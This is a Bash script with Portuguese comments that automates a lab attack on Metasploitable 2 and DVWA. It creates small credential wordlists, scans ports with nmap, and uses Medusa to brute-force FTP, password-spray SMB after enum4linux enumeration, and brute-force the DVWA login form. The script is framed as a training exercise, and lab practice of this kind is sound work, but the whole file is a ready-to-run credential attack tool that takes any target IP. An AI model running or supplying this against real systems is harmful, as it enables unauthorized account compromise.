#!/bin/bash

# ==========================================
# Automação de Laboratório: Kali + Medusa
# Alvo: Metasploitable 2 / DVWA (Ambiente Controlado)
# ==========================================

if [ -z "$1" ]; then
    echo "Uso: ./auto_lab.sh <IP_DO_METASPLOITABLE>"
    echo "Exemplo: ./auto_lab.sh 192.168.56.101"
    exit 1
fi

TARGET=$1
mkdir -p wordlists evidencias images

echo "[+] Criando wordlists simples..."
cat <<EOF > wordlists/users.txt
msfadmin
admin
user
postgres
service
guest
EOF

cat <<EOF > wordlists/passwords.txt
msfadmin
admin
password
123456
postgres
toor
EOF

echo "[+] 1/4 - Verificando portas abertas no alvo ($TARGET)..."
nmap -p 21,80,139,445 -sV $TARGET -oN evidencias/nmap_scan.txt

echo "[+] 2/4 - Executando Força Bruta em FTP (Medusa)..."
medusa -h $TARGET -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -O evidencias/medusa_ftp.txt

echo "[+] 3/4 - Enumerando usuários SMB e executando Password Spraying..."
enum4linux -U $TARGET > evidencias/enum4linux_smb.txt 2>&1
# Password spraying testando uma senha comum ('msfadmin') para vários usuários
medusa -h $TARGET -U wordlists/users.txt -p msfadmin -M smbnt -t 4 -O evidencias/medusa_smb_spray.txt

echo "[+] 4/4 - Executando Força Bruta em Formulário Web (DVWA)..."
# Nota: Certifique-se de que o DVWA está com Security Level = Low
medusa -h $TARGET -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 4 -O evidencias/medusa_dvwa.txt

echo "=========================================="
echo "[✔] Automação concluída!"
echo "Verifique os resultados na pasta: ./evidencias/"
echo "=========================================="
